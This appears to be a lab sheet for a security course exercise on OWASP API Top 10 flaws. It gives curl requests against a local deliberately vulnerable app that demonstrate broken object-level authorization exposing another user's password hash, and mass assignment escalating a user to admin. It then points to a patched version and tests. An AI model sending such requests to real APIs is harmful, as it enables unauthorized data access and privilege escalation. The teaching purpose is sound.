# Lab 3.5 — API attacks (OWASP API Top 10)

1. `python vulnerable.py`
2. BOLA + data exposure: `curl -H 'Authorization: Bearer tok-alex' http://127.0.0.1:5000/api/v1/users/2` (sam's record, password hash included)
3. Mass assignment: `curl -X PUT -H 'Authorization: Bearer tok-alex' -H 'Content-Type: application/json' -d '{"role":"admin","credit":9999}' http://127.0.0.1:5000/api/v1/users/1`
4. Do it in Postman or Burp Repeater too: add fields the UI never sends.
5. Read `WRITABLE` and `PUBLIC_FIELDS` in `patched.py`, then `pytest -v`.

**Takeaway:** check ownership per object, accept only fields you expect, return only fields they need.
